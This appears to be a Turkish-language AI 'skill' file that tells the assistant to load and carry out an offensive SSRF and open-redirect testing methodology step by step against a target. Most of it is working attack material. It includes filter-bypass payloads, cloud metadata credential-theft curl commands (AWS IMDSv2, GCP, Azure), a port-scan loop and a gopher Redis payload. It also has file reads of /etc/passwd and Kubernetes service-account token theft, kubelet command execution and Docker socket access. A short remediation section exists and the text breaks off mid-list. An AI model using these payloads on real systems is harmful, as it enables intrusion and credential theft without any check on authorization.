---
name: offensive-ssrf
description: "Server-Side Request Forgery test kontrol listesi: SSRF keşfi, out-of-band ile blind SSRF, cloud metadata endpoint'leri (AWS/GCP/Azure), SSRF filtre bypass teknikleri (IP kodlama, DNS rebinding, redirect zincirleri) ve SSRF'den RCE'ye yükseltme. Web uygulaması SSRF testi ve bug bounty için kullanılır. | Birleştirilen tetikleyici: Open redirect zafiyeti test kontrol listesi: parametre tespiti, bypass teknikleri (URL kodlama, çift eğik çizgi, CRLF injection, protokol iş"
---

## Instructions for Claude

Bu skill aktifken:
1. Aşağıdaki metodolojinin tamamını operasyonel kontrol listen olarak yükle ve uygula
2. Kullanıcı aksini belirtmedikçe adımları sırayla takip et
3. Her tekniğin mevcut hedef/bağlam için uygunluğunu değerlendir
4. Kontrol listesinde tamamlanan maddeleri takip et
5. Bulgulara göre sonraki adımları öner

---

## Tam Metodoloji

# Server-Side Request Forgery (SSRF)

## Kısayol

- SSRF'e yatkın özellikleri tespit et ve ileride referans olması için not al.
- Blind SSRF tespiti için bir callback dinleyicisini çevrimiçi servis, Netcat veya Burp'in Collaborator özelliğiyle kur.
- Potansiyel zafiyetli endpoint'lere yaygın iç adresleri veya callback dinleyicinin adresini gönder.
- Sunucunun SSRF'i doğrulayan bilgilerle yanıt verip vermediğini kontrol et. Blind SSRF durumunda hedef sunucudan gelen istekler için sunucu loglarını kontrol et.
- Blind SSRF durumunda, farklı host'lara veya port'lara istek yaptığında sunucu davranışının değişip değişmediğini kontrol et.
- SSRF koruması uygulanmışsa, bu bölümde anlatılan stratejilerle bypass etmeyi dene.
- SSRF'i yükseltmek için bir taktik seç.

```mermaid
flowchart LR
    A[Identify SSRF Vectors] --> B[Setup Callback Listener]
    B --> C[Test Internal Addresses]
    C --> D{Response Contains\nInternal Data?}
    D -->|Yes| E[Basic SSRF Confirmed]
    D -->|No| F[Check Callback\nListener Logs]
    F --> G{Callbacks\nReceived?}
    G -->|Yes| H[Blind SSRF Confirmed]
    G -->|No| I[Try Bypass Techniques]
    I --> J[Retest with Bypasses]
    E --> K[Escalate SSRF]
    H --> K
    J --> D
```

## Mekanizmalar

Server-Side Request Forgery (SSRF), saldırganın sunucu tarafında çalışan uygulamayı istenmeyen bir konuma istek yapmaya zorladığı bir zafiyettir. Başarılı bir SSRF saldırısında saldırgan sunucuyu şunlara bağlanmaya zorlayabilir:

- Organizasyonun altyapısı içindeki iç servisler
- İnternetteki dış sistemler
- Aynı sunucudaki servisler (localhost)
- Cloud servis sağlayıcısı metadata endpoint'leri

```mermaid
graph TD
    A[Attacker] -->|Sends crafted request| B[Vulnerable Web App]
    B -->|Makes request to| C[Unintended Target]
    C -->|Responds with data| B
    B -->|Includes response data| A

    subgraph "Possible Targets"
        C
        D[Internal Network Services]
        E[Cloud Metadata Service]
        F[External Web Services]
        G[Local Services on Same Server]
    end

    C --- D
    C --- E
    C --- F
    C --- G
```

SSRF türleri:

- **Temel SSRF**: İç/dış kaynaklara doğrudan istekler
- **Blind SSRF**: Yanıt döndürülmez, ama istekler yine de gerçekleşir
- **Semi-blind SSRF**: Yanıtlarda sınırlı bilgi döndürülür
- **Time-based SSRF**: Yanıt süreleri farklılığında tespit edilir
- **Out-of-band SSRF**: Veri kaçırma (data exfiltration) için ikincil kanal kullanılır

## Hunt

### SSRF Vektörlerinin Tespiti

- **URL Girdi Alanları**:
  - Web sitesi önizleme üreticileri
  - URL'den doküman/görsel içe aktarma
  - Dış servislerle API entegrasyonları
  - Webhook yapılandırmaları
  - PDF/dosya yükleme/screenshot çıktı işlevleri

- **Proxy İşlevselliği**:
  - Web proxy'leri
  - İçerik getiriciler (fetcher)
  - API gateway'leri
  - Çeviri servisleri

- **Dosya İşleme**:
  - Medya dönüşüm araçları
  - Doküman işlemcileri
  - Dış varlık (external entity) desteği olan XML/JSON işlemcileri

- **Entegrasyon Noktaları**:
  - Üçüncü parti servis bağlantıları
  - Cloud storage entegrasyonları
  - İzleme sistemleri
  - Webhook endpoint'leri

```mermaid
mindmap
  root((SSRF Vectors))
    URL Input Fields
      Website Previews
      URL Imports
      API Integrations
      Webhooks
      PDF/Screenshot Export
    Proxy Functionality
      Web Proxies
      Content Fetchers
      API Gateways
      Translation Services
    File Processing
      Media Converters
      Document Processors
      XML/JSON Processors
    Integration Points
      Third-party Services
      Cloud Storage
      Monitoring Systems
      Webhook Endpoints
```

### Test Metodolojisi

1. **Parametreleri Tespit Et**: URL veya host adı parametrelerini bul
2. **Dinleyiciyi Kur**: Callback'leri tespit edecek bir sistem yapılandır
   - Benzersiz URL'li herkese açık sunucu
   - Burp Collaborator
   - Interactsh veya canarytokens.org gibi araçlar
3. **İç Erişimi Test Et**: İç kaynaklara erişmeyi dene
   ```
   http://localhost:port
   http://127.0.0.1:port
   http://0.0.0.0:port
   http://internal-service.local
   http://169.254.169.254/ (cloud metadata)
   ```
4. **Yanıtları Gözlemle**: Şunları kontrol et:
   - Yanıt süresi farkları
   - Hata mesajları
   - İçerik sızması
   - Sunucunuza yapılan callback'ler

```mermaid
sequenceDiagram
    participant Attacker
    participant WebApp as Vulnerable Web App
    participant Internal as Internal Services
    participant CallbackServer as Attacker's Callback Server

    Note over Attacker,CallbackServer: Phase 1: Basic SSRF Testing

    Attacker->>WebApp: Request with Internal URL<br>(http://localhost:8080)
    WebApp->>Internal: Makes request to internal service
    Internal->>WebApp: Response from internal service
    WebApp->>Attacker: Leaked internal response

    Note over Attacker,CallbackServer: Phase 2: Blind SSRF Testing

    Attacker->>WebApp: Request with Callback URL<br>(http://attacker-server.com/unique-id)
    WebApp->>CallbackServer: Makes request to callback server
    CallbackServer->>Attacker: Log notification of request

    Note over Attacker,CallbackServer: Phase 3: Bypass Testing

    Attacker->>WebApp: Request with Obfuscated URL<br>(http://127.0.0.1.attacker.com)
    WebApp->>CallbackServer: Makes request due to parser confusion
    CallbackServer->>Attacker: Log notification of successful bypass
```

### Bypass Teknikleri Avı

- Kısmi doğrulama veya URL ayrıştırma sorunlarını ara
- Şema değişikliklerini test et (http→https, http→file)
- Farklı IP biçimlerini dene (decimal, octal, hex)
- İzin veriliyorsa URL kısaltıcıları kullan
- DNS rebinding imkânlarını kontrol et

## Bypass Teknikleri

### Allowlist Bypass'ları

- **Open Redirect'ler**: Redirect parametreleri için izin verilen domainlerle kullanım
  ```
  https://allowed-domain.com/redirect?url=http://internal-server
  ```
- **DNS Aldatma (DNS Spoofing)**: Allowlist'ten süresi geçmiş domainleri kaydet
- **Subdomain Ele Geçirme**: İzin verilen domainlerin subdomainlerine kontrol sahibi ol
- **Path Traversal**: `https://allowed-domain.com@evil.com`

### Denylist Bypass'ları

- **Alternatif IP Gösterimleri**:
  ```
  http://127.0.0.1/
  http://127.1/
  http://0177.0.0.1/
  http://0x7f.0.0.1/
  http://2130706433/ (decimal representation)
  ```
- **IPv6 Varyasyonları**:
  ```
  http://[::1]/
  http://[::127.0.0.1]/
  http://[0:0:0:0:0:ffff:127.0.0.1]/
  ```
- **Domain Çözümleri (Resolution)**:
  ```
  http://localhost.evil.com/ (when attacker controls evil.com DNS)
  http://spoofed-domain/ (with modified /etc/hosts)
  ```
- **URL Kodlama (Encoding) İstismarı**:
  ```
  http://127.0.0.1/ → http://127%2e0%2e0%2e1/
  http://localhost/ → http://%6c%6f%63%61%6c%68%6f%73%74/
  ```
- **Standart Dışı Port'lar**: Standart olmayan portlarda standart servislere erişme
- **Büyük/Küçük Harf Manipülasyonu**: `http://LoCaLhOsT/`
- **URL Şema Karışıklığı**: `http:////localhost/`

```mermaid
flowchart TD
    A[SSRF Protection Bypass] --> B[Allowlist Bypass]
    A --> C[Denylist Bypass]

    B --> B1[Open Redirects]
    B --> B2[DNS Spoofing]
    B --> B3[Subdomain Takeover]
    B --> B4[Path Traversal]

    C --> C1[IP Representation Tricks]
    C1 --> C1a[Decimal: 2130706433]
    C1 --> C1b[Octal: 0177.0.0.1]
    C1 --> C1c[Hex: 0x7f.0.0.1]
    C1 --> C1d[Shortened: 127.1]

    C --> C2[IPv6 Variations]
    C2 --> C2a["[::1]"]
    C2 --> C2b["[::127.0.0.1]"]

    C --> C3[Domain Tricks]
    C3 --> C3a[localhost.evil.com]
    C3 --> C3b[spoofed-domain]

    C --> C4[Encoding Tricks]
    C4 --> C4a[URL Encoding]
    C4 --> C4b[Double Encoding]

    C --> C5[Schema Confusion]
    C5 --> C5a["http:////localhost"]

    style A fill:#f96,stroke:#333,stroke-width:2px,color:#333
    style B fill:#aae,stroke:#333,color:#333
    style C fill:#aae,stroke:#333,color:#333
```

### Az Bilinen Teknikler

- **DNS Rebinding**: Bağlantı ortasında DNS çözümünü değiştirme
- **Temporal Intents**: Eski DNS çözümüne dayanma
- **Çift URL Kodlama**: Zaten kodlanmış değerleri yeniden kodlama
- **Unicode Normalizasyonu**: Benzer görünen karakterleri kullanma
- **Protokol Düşürme (Protocol Downgrade)**: https'den http'ye geçme

### Ek Cloud Endpoint'leri

- **Alibaba Cloud**: `http://100.100.100.200/latest/meta-data/`
- **Packet Cloud**: `https://metadata.packet.net/userdata`
- **ECS Task**: `http://169.254.170.2/v2/credentials/`
- **OpenStack**: `http://169.254.169.254/openstack/latest/meta_data.json`

### Diğer Bypass Yöntemleri

- **Zayıf Ayrıştırıcı (Parser) İstismarları**:
  ```
  http://127.1.1.1:80\@127.2.2.2:80/
  http://127.1.1.1:80\@@127.2.2.2:80/
  http://127.1.1.1:80:\@@127.2.2.2:80/
  ```
- **Filtre Bypass'ı**:
  ```
  0://evil.com:80;http://google.com:80/
  ```
- **Kapsüllü Alfanümerikler (Enclosed Alphanumerics)**: Normal karakterlere benzer şekilde görünen özel Unicode karakterleri kullanma
  ```
  http://ⓔⓧⓐⓜⓟⓛⓔ.ⓒⓞⓜ
  ```
- Host header istismarı (`Host:` veya `X-Forwarded-Host:`) gevşek arka uç proxy'lerine karşı
- Basit regex kontrollerinden kaçmak için Unicode homoglyph host adları (ör., ⅰⅱⅲ.local)
- İç host adlarını sızdırmak için DNS-over-HTTPS sorgulaması (`https://dns.google/resolve?name=…`)

### PDF SSRF Sömürüsü

SSRF PDF render işlevselliğinde ortaya çıktığında SVG istismarda kullanılabilir:

```xml
<svg xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1" class="highcharts-root" width="800" height="500">
    <g>
        <foreignObject width="800" height="500">
            <body xmlns="http://www.w3.org/1999/xhtml">
                <iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="500"></iframe>
            </body>
        </foreignObject>
    </g>
</svg>
```

### Ek IP Gösterim Bypass'ları

```
http://%32%31%36%2e%35%38%2e%32%31%34%2e%32%32%37
http://%73%68%6d%69%6c%6f%6e%2e%63%6f%6d
http://0330.072.0326.0343
http://033016553343
http://0x0NaN0NaN
http://0xNaN.0xaN0NaN
http://0xNaN.0xNa0x0NaN
http://shmilon.0xNaN.undefined.undefined
http://NaN
http://0NaN
http://0NaN.0NaN
```

## Zafiyetler

### Yaygın SSRF Zafiyetleri

#### Cloud Metadata Erişimi

- **AWS**: `http://169.254.169.254/latest/meta-data/` (IMDSv2 artık varsayılardır; önce `PUT /latest/api/token` ile bir session token edinin ve `X-aws-ec2-metadata-token` içinde dahil edin)

**AWS IMDSv2 Session Token Bypass Teknikleri:**

Çok sayıda SSRF filtresi `169.254.169.254`'ü engeller ancak iki adımlı IMDSv2 akışını gözden kaçırır:

```python
# Step 1: Obtain session token (requires PUT request)
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600

# If application supports PUT via SSRF parameter:
# Example 1: Via parameter that accepts methods
POST /api/fetch
{
  "url": "http://169.254.169.254/latest/api/token",
  "method": "PUT",
  "headers": {"X-aws-ec2-metadata-token-ttl-seconds": "21600"}
}

# Example 2: Via URL scheme that triggers PUT
http://vulnerable.com/proxy?url=http://169.254.169.254/latest/api/token&method=PUT

# Step 2: Use token to access metadata
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE
X-aws-ec2-metadata-token: <TOKEN_FROM_STEP1>
```

**IMDSv2 Bypass Senaryoları:**

1. Uygulama SSRF içinde özel HTTP metotlarını destekler
2. Sunucu tarafı HTTP istemcisi, istek parametresinden metodu alır
3. HTTP parametre polüasyonu (GET ile PUT semantiğini karıştırma)
4. Bilinçli olarak PUT'u destekleyen uygulamalar üzerinden SSRF (webhook'lar, API gateway'leri)
5. Metot override headerlarını ileten zafiyetli proxy sunucuları (`X-HTTP-Method-Override: PUT`)

- **Azure**: `http://169.254.169.254/metadata/instance` (header `Metadata: true` ve `api-version` gerektirir; alternatif IP `http://168.63.129.16/metadata/instance`)
- **DigitalOcean**: `http://169.254.169.254/metadata/v1.json`
- **Equinix Metal**: `http://169.254.169.254/metadata` (eski `metadata.packet.net` artık buraya yönlendiriyor)
- **Google Cloud**: `http://metadata.google.internal/computeMetadata/v1/`
- **Oracle Cloud**: `http://169.254.169.254/opc/v1/instance/`

#### İç Servis Erişimi

- **Yönetici Arayüzleri**: `http://localhost:8080/admin`
- **Veritabanları**: `http://localhost:3306`, `http://localhost:27017`
- **Önbellek (Cache) Sunucuları**: `http://localhost:6379` (Redis)
- **Yönetim API'leri**: `http://localhost:8500` (Consul)
- **Geliştirme Sunucuları**: `http://localhost:3000`, `http://localhost:8000`

#### Protokol İstismarı

- **File Protokolü**: `file:///etc/passwd`
- **Dict Protokolü**: `dict://localhost:6379/info`
- **Gopher Protokolü**: `gopher://localhost:25/`
- **TFTP Protokolü**: `tftp://localhost:69/`
- **LDAP Protokolü**: `ldap://localhost:389/`
- **HTTP/2 Coalescing**: SAN eşleşen host adları arasında yeniden kullanılan TLS bağlantıları host tabanlı filtreleri bypass edebilir
- **h2c Upgrade**: Açık metin HTTP/2 upgrade (`PRI * HTTP/2.0`) şema filtrelerinden sızabilir
- **IPv6-mapped IPv4**: `http://[::ffff:127.0.0.1]` ve `http://[::ffff:7f00:1]`
- **Zone-scoped IPv6**: `http://[fe80::1%25lo0]:80` basit doğrulayıcıları kafa karıştırabilir

```mermaid
graph TB
    A[SSRF Vulnerability]
    A --> B[Cloud Metadata<br>Exploitation]
    A --> C[Internal Service<br>Access]
    A --> D[Protocol<br>Abuse]

    B --> B1["AWS: 169.254.169.254"]
    B --> B2["GCP: metadata.google.internal"]
    B --> B3["Azure: 169.254.169.254/metadata"]

    C --> C1["Admin: localhost:8080/admin"]
    C --> C2["DB: localhost:3306, 27017"]
    C --> C3["Cache: localhost:6379"]
    C --> C4["DevSrv: localhost:3000, 8000"]

    D --> D1["file:///etc/passwd"]
    D --> D2["dict://localhost:6379"]
    D --> D3["gopher://localhost:25"]
    D --> D4["ldap://localhost:389"]

    style A fill:#b7b,stroke:#333,stroke-width:2px,color:#333
    style B fill:#aae,stroke:#333,color:#333
    style C fill:#aae,stroke:#333,color:#333
    style D fill:#aae,stroke:#333,color:#333
```

### Yaygın SSRF Parametreleri

```
url, dest, redirect, uri, path, continue, window, next, data, reference,
site, html, val, validate, domain, callback, return, page, feed, host,
port, to, out, view, dir, origin, source, endpoint, proxy, fetch, img_url
link, site_url, media_url
```

## Metodolojiler

### Araçlar

- **Burp Suite Eklentileri**:
  - Collaborator
  - SSRF Scanner
  - Param Miner
  - Turbo Intruder
- **Özel SSRF Araçları**:
  - SSRFmap
  - Gopherus
  - SSRF Sheriff
  - Interactsh
- **Ağ Yardımcı Araçları**:
  - Netcat
  - TCPDump
  - Wireshark
- **Payload Üreticileri**:
  - PayloadsAllTheThings (SSRF bölümü)
  - FuzzDB

### Test Süreci

```mermaid
graph TD
    A[Start SSRF Testing] --> B[Initial Discovery]
    B --> B1[Map Entry Points]
    B --> B2[Setup OOB Detection]
    B --> B3[Test External URLs]
    B --> B4[Analyze Responses]

    B4 --> C{Potential SSRF?}
    C -->|Yes| D[Vulnerability Confirmation]
    C -->|No| E[Test Different Parameters]
    E --> B4

    D --> D1[Test Internal Resources]
    D --> D2[Test Blind SSRF]
    D --> D3[Test Protocol Support]

    D3 --> F{Vulnerability Confirmed?}
    F -->|Yes| G[Exploitation]
    F -->|No| H[Test Bypass Techniques]
    H --> D1

    G --> G1[Port Scanning]
    G --> G2[Cloud Metadata Access]
    G --> G3[Protocol-Specific Exploitation]
    G --> G4[File Access]

    G4 --> I[Documentation/Reporting]

    style A fill:#f9f,stroke:#333,stroke-width:2px,color:#333
    style C fill:#ff9,stroke:#333,stroke-width:2px,color:#333
    style F fill:#ff9,stroke:#333,stroke-width:2px,color:#333
    style I fill:#9f9,stroke:#333,stroke-width:2px,color:#333
```

#### İlk Keşif

1. URL veya dosya yolları kabul eden tüm uygulama giriş noktalarını haritala
2. Out-of-band tespit sunucusunu kurun (ör., Burp Collaborator)
3. Zararsız bir dış URL ile test edin (ör., `https://your-server.com/ssrf-test`)
4. Yanıtları analiz edin ve callback'leri kontrol edin

#### Zafiyet Doğrulama

1. Yaygın iç kaynaklara erişimi test edin:

   ```
   http://localhost/
   http://127.0.0.1:22/
   http://127.0.0.1:3306/
   http://169.254.169.254/
   ```

2. Time delay'lerle blind SSRF test edin:

   ```
   http://slowwly.robertomurray.co.uk/delay/5000/url/http://www.google.com
   ```

3. Protokol desteğini doğrulayın:
   ```
   file:///etc/passwd
   gopher://localhost:25/xHELO%20localhost
   ```

#### Sömürü

1. **Port Tarama**:

   ```
   for port in {1..65535}; do
     curl -s "https://target.com/api?url=http://localhost:$port" -o /dev/null
     if [ $? -eq 0 ]; then echo "Port $port is open"; fi
   done
   ```

2. **Cloud Metadata Erişimi**:

   ```
   # AWS
    # IMDSv2 requires first fetching a token
    curl -s -X PUT "https://target.com/api?url=http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"
    # then include it
    curl -s "https://target.com/api?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE" -H "X-aws-ec2-metadata-token: TOKEN"
   # Then query the specific role
   curl -s "https://target.com/api?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME"

   # GCP
   curl -s "https://target.com/api?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" -H "Metadata-Flavor: Google"

    # Azure
    curl -s "https://target.com/api?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01" -H "Metadata: true"
   ```

3. **Gopher Protokol Sömürüsü** (Redis örneği):

   ```
   gopher://127.0.0.1:6379/_SET%20ssrfkey%20%22Hello%20SSRF%22%0D%0ACONFIG%20SET%20dir%20%2Ftmp%2F%0D%0ACONFIG%20SET%20dbfilename%20redis.dump%0D%0ASAVE%0D%0AQUIT
   ```

4. **Dosya Erişimi**:
   ```
   file:///etc/passwd
   file:///proc/self/environ
   file:///var/www/html/config.php
   ```

#### Bypass Testleri

1. IP gösterim varyasyonlarını test edin:

   ```
   http://127.0.0.1/
   http://2130706433/
   http://0x7f.0.0.1/
   http://017700000001/
   ```

2. URL kodlama (encoding) ile test edin:

   ```
   http://127.0.0.1/ → http://127%2e0%2e0%2e1/
   ```

3. Open redirect'lerle test edin:

   ```
   https://allowed-domain.com/redirect?url=http://internal-server
   ```

4. Modern araçlarla DNS rebinding test edin:

**Modern DNS Rebinding Araçları:**

- **1u.ms** - Çevrimiçi DNS rebinding servisi (rebinder.net'in halefi)
- **Singularity of Origin** - GUI'si ileri düzey bir rebinding araç seti
- **rbndr.us** - Pentesting için basit rebinding (biçim: `make-<ip1>-<ip2>-rbndr.us`)
- **lockyfork/rebind** - Kendi sunucularınızda barındırılan rebinding sunucusu için Docker container'ı
- **DNSRebindToolkit** - Python tabanlı özelleştirilebilir rebinding sunucusu

Örnek kullanım:

```bash
# Using rbndr.us: first resolves to your server, then to internal IP
curl http://make-1.2.3.4-127.0.0.1-rbndr.us

# Using 1u.ms
curl http://1u.ms/A-127.0.0.1:1-2  # Alternates between external and localhost
```

### Raporlama

- Etkilenen endpoint'i ve parametreleri belgeleyin
- Kapsamlı bir kanıt (concept of proof, PoC) sunun
- Potansiyel etkiyi açıklayın (veri erişimi, iç ağı keşif vb.)
- Zafiyet için özel düzeltme önerin
- İşe yaradığı doğrulanan bypass tekniklerini dahil edin

## Yükseltme (Escalate)

- Zafiyetli başka bir makineyi tespit etmek için ağ taraması yapın
- Cloud makinelerinden instance metadata çekin
- Kubernetes pivot: SSRF konumundan yaygın iç servisleri test edin

### Kubernetes'e Özgü SSRF Saldırı Yüzeyi

#### Servis Hesabı (Service Account) Token Hırsızlığı

```bash
# From SSRF vantage point:

# 1. Kubelet API (often unauthenticated or weakly authenticated)
curl http://127.0.0.1:10250/pods        # List all pods on node
curl http://127.0.0.1:10250/run/<namespace>/<pod>/<container> -d "cmd=id"  # Execute commands
curl http://127.0.0.1:10255/pods        # Read-only port (legacy, often still open)

# 2. Extract service account token
curl file:///var/run/secrets/kubernetes.io/serviceaccount/token
# Or via SSRF
http://vulnerable-app?url=file:///var/run/secrets/kubernetes.io/serviceaccount/token

# 3. Use service account to access Kubernetes API
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -H "Authorization: Bearer $TOKEN" \
     https://kubernetes.default.svc/api/v1/namespaces/default/pods

# 4. List secrets
curl -H "Authorization: Bearer $TOKEN" \
     https://kubernetes.default.svc/api/v1/namespaces/default/secrets
```

#### Servis Ağ Sonuçları (Mesh) Metadata Erişimi

**Istio/Envoy:**

```bash
# Envoy admin interface (often exposed on localhost)
http://127.0.0.1:15000/config_dump      # Full mesh configuration, certificates, endpoints
http://127.0.0.1:15000/clusters         # Upstream services and health
http://127.0.0.1:15000/stats            # Detailed metrics
http://127.0.0.1:15000/certs            # TLS certificates
http://127.0.0.1:15001/                 # Envoy admin on alternative port

# Pilot discovery service
http://127.0.0.1:8080/debug/endpointz   # Service endpoints
http://127.0.0.1:8080/debug/configz     # Pilot configuration
```

**Linkerd:**

```bash
# Linkerd proxy admin
http://127.0.0.1:4191/metrics           # Prometheus metrics (leaks service topology)
http://127.0.0.1:4191/ready             # Readiness endpoint
http://127.0.0.1:4140/                  # Inbound proxy admin
```

**Consul Connect:**

```bash
http://127.0.0.1:8500/v1/agent/self     # Agent configuration
http://127.0.0.1:8500/v1/catalog/services  # Service catalog
```

#### Container Çalışma Süresi (Runtime) Socket Erişimi

```bash
# Docker socket (if mounted - common in CI/CD containers)
# Via SSRF translate unix socket to HTTP
unix:///var/run/docker.sock

# Example: List containers
curl --unix-socket /var/run/docker.sock http://localhost/v1.40/containers/json

# Via SSRF (if application supports unix sockets):
http://vulnerable-app?url=unix:///var/run/docker.sock:/v1.40/containers/json

# containerd socket
unix:///run/containerd/containerd.sock

# CRI-O socket
unix:///var/run/crio/crio.sock
```

#### Container Metadata Servisleri

```bash
# ECS Task Metadata Endpoint (AWS ECS/Fargate)
http://169.254.170.2/v2/metadata        # Task metadata
http://169.254.170.2/v2/credentials     # IAM credentials for task role
http://169.254.170.2/v2/stats           # Task stats
http://169.254.170.2/v3/                # v3 endpoint

# GCP Cloud Run metadata
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# Requires header: Metadata-Flavor: Google

# Azure Container Instances
http://169.254.169.254/metadata/instance?api-version=2021-02-01
# Requires header: Metadata: true
```

#### Kubernetes Dashboard ve Yönetim Araçları

```bash
# Kubernetes Dashboard (if exposed internally)
http://kubernetes-dashboard.kube-system.svc.cluster.local

# Prometheus
http://prometheus.monitoring.svc.cluster.local:9090/api/v1/query?query=up

# Grafana
http://grafana.monitoring.svc.cluster.local:3000

# ArgoCD
http://argocd-server.argocd.svc.cluster.local

# Rancher
http://rancher.cattle-system.svc.cluster.local
```

## Düzeltme Önerileri

### Girdi Doğrulama

- Katı URL doğrulama uygulayın
- Domainler ve IP aralıkları için allowlist kullanın
- URL şemaları/protokolleri doğrulayın
- Rate limiting uygulayın
- Katmanlı allowlist uygulayın: şeme → ağ aralığı → domain sırasıyla doğrulayın

### Ağ Kontrolleri

- İç ağları segmentetrize edin
- Çıkış (egress) filtreleme kullanın
- Uygun firewall kuralları uygulayın
- Kullanılmayan URL şemalarını devre dışı bırakın
- EC2 metadata'ya ihtiyacı olmayan workload'lar için IMDSv2 token alma yolunu (`PUT /latest/api/token`) engelleyin
- HTTP/2 coalescing'i hafifletmek için her yeni TLS bağlantısında SNI ve ilk `Host` header'ının eşleştiğini doğrulayın
- Kullanıcı kaynaklı fetch'leri, DNS çözümünden sonra allowlist'ler ve IP aralığı kontrolleri uygulayan sandbox'lı bir egress (çıkış) proxy'de sonlandırın
- Özel adres alanına redirect'leri engelleyin; her redirect atlama adımında hedefin tekrar doğrulayın

### Uygulama Tasarımı

- Cloud kaynakları için pre-signed URL'ler kullanın
- Uygun erişim kontrolleri uygulayın
- Tüm URL işleyicileri için güvenli varsayılanlar kullanın
- İstek timeout'ları uygulayın
- Güvenilir bir RFC-3986 ayrıştırıcıyla katı ve iki aşamalı URL doğrulaması: önce şeme/host doğrulayın, ardından IP/CIDR'i çözüp doğrulayın
- Keyfi URL yerine kaynak ID ile getirmeyi tercih edin; kaçınılmazsa HMAC imzalı callback'ler ve kuyruk tabanlı fetcher'lar kullanın

## Gerçek Dünya Örnekleri

### Vaka Çalışmaları

- Capital One Breach (2019)
  - Metadata servisinin istismarı
  - Etki: 100M+ müşteri kaydı sızdı
- Gitlab SSRF (2019)
  - İmport özelliğinde hatalı URL doğrulama
  - İç servislere erişime olanak tanıdı
- Microsoft Purview SSRF (2025)
  - Yanlış yapılandırılmış proxy endpoint metadata servisine erişim sağladı ve çapraz kiracı (cross-tenant) veri iflagına yol açtı

### Yaygın Saldırı Senaryoları

- Kimlik bilgisi hırsızlığına yol açan cloud metadata erişimi
- Port taramasıyla iç servis numaralandırma
- Gopher protokolü üzerinden Redis yetkisiz erişimi
- İç erişimle Jenkins istismarı

## Framework'e Özgü SSRF

### Node.js

- Axios doğrulama bypass teknikleri
- `http-proxy` hatalı yapılandırmaları
- `request` modülü zafiyetleri
- Axios path-relative URL bypass (CVE-2024-39338) — ≥ 1.7.4'e yükselt

### Python

- `requests` kütüphanesi güvenlik hususları
- `urllib` ayrıştırma tutarsızlıkları
- Flask/Django SSRF önleme

### Java

- `URLConnection` güvenlik uygulamaları
- Spring framework korumaları
- Apache HttpClient hususları
- Apache CXF Aegis databinding SSRF (CVE-2024-28752)

## Birleştirilen kaynak: `offensive-open-redirect`
> Önceki B/C becerisinden korunan benzersiz talimatlar ve tetikleyiciler.

# Open Redirect (Açık Yönlendirme) Zafiyetleri
- Yönlendirme URL parametrelerini ara. Bunlar parametre tabanlı open redirect'e karşı zafiyetli olabilir.
- Referer tabanlı yönlendirme yapan sayfaları ara. Bunlar referer tabanlı open redirect adaylarıdır.
- Bulduğun sayfaları ve parametreleri open redirect açısından test et.
- Sunucu open redirect'i engelliyorsa, yukarıda geçen koruma bypass tekniklerini dene.
- Bulduğun open redirect'i diğer bug zincirlerin içinde nasıl kullanabileceğini düşün.
participant Victim
participant TrustedSite
participant AttackerSite
Victim->>TrustedSite: Click malicious link<br/>trusted.com/redirect?url=evil.com
Note over TrustedSite: Inadequate URL validation
TrustedSite->>Victim: HTTP 302 Redirect to evil.com
Victim->>AttackerSite: Automatic redirect
AttackerSite->>Victim: Malicious content
Open redirect'e yol açan temel teknik kusurlar:
- **Yetersiz URL Doğrulaması**: Yönlendirme hedefinin usulünce doğrulanmaması
- **Hatalı Allowlist Uygulaması**: Bypass edilebilen kusurlu doğrulama mantığı
- **Yetersiz Temizleme (Sanitization)**: Özel karakterlerin veya kodlamanın yanlış işlenmesi
- **İstemci Tarafı Girdisine Güvenme**: Yönlendirme için kullanıcı kaynaklı parametrelerin doğrulama yapılmadan kullanılması
- Tarayıcılar `javascript:` navigasyonlarını çapraz-uygulama (cross-origin) bağlamlarda daha sıkı kısıtlar; ancak birçok uygulama yönlendirmeleri istemciye iletir. 3xx döndürmeden önce sunucu tarafında doğrula.
- OAuth/SSO yığınları giderek tam `redirect_uri` eşleşmesi istiyor; kısmi/yol-bazlı allowlist'leri ve büyük/küçük harf-kodlama uyumsuzluklarını test et.
- Mobil deep linkler: open redirect'ler uygulama bağlantısı ele geçirmeye yükseltilebilir; Android'de `intent:` URL'lerini ve iOS universal link fallback'lerini test et.
### Modern Tarayıcı Davranışları
- **Chrome 120+ Kısıtlamaları**: Çapraz-site yönlendirmelere karşı artırılmış koruma; uygulama belirli yönlendirme zincirlerine dayanıyorsa test et
- **SameSite Cookie Etkileri**: Varsayılan `SameSite=Lax` yönlendirme akışlarını etkiler; kimlik doğrulama durumunun korunmasını test et
- **Referrer-Policy Etkisi**: `no-referrer` veya `strict-origin` yönlendirme tespitini bozabilir; loglama/analitik bağımlılıklarını test et
- **COOP/COEP Başlıkları**: Cross-Origin-Opener-Policy popup tabanlı OAuth akışlarını bozabilir
- **Fenced Frames**: Yeni iframe alternatifi, izole bağlamlarda yönlendirme zincirlerini etkiler
Open redirect'ler çeşitli uygulama desenlerinde bulunabilir:
- **URL Parametre Yönlendirmeleri**: Açık yönlendirme parametreleri (ör. `?redirect=`, `?url=`, `?next=`)
- **Yol Tabanlı Yönlendirmeler**: Yönlendirme tetikleyen URL yolları (ör. `/redirect/https://example.com`)
- **Referer Tabanlı Yönlendirmeler**: HTTP Referer başlığına dayanan yönlendirmeler
- **Kimlik Doğrulama Sonrası Yönlendirmeler**: Giriş veya kimlik doğrulama akışları sonrasındaki dönüş URL'leri
- **URL Kısaltıcılar**: Genişletilmiş URL'lere yönlendiren servisler
- **Framework Yönlendirici Endpoint'leri**: Web framework'lerindeki adanmış yönlendirme işlevleri
### Open Redirect Zafiyetlerinin Tespiti
#### Hedef Keşfi
1. **Yönlendirme Parametrelerini Tespit Et**:
- Yaygın yönlendirme parametre adları:
redirect, redirect_to, url, link, goto, return, returnTo, destination,
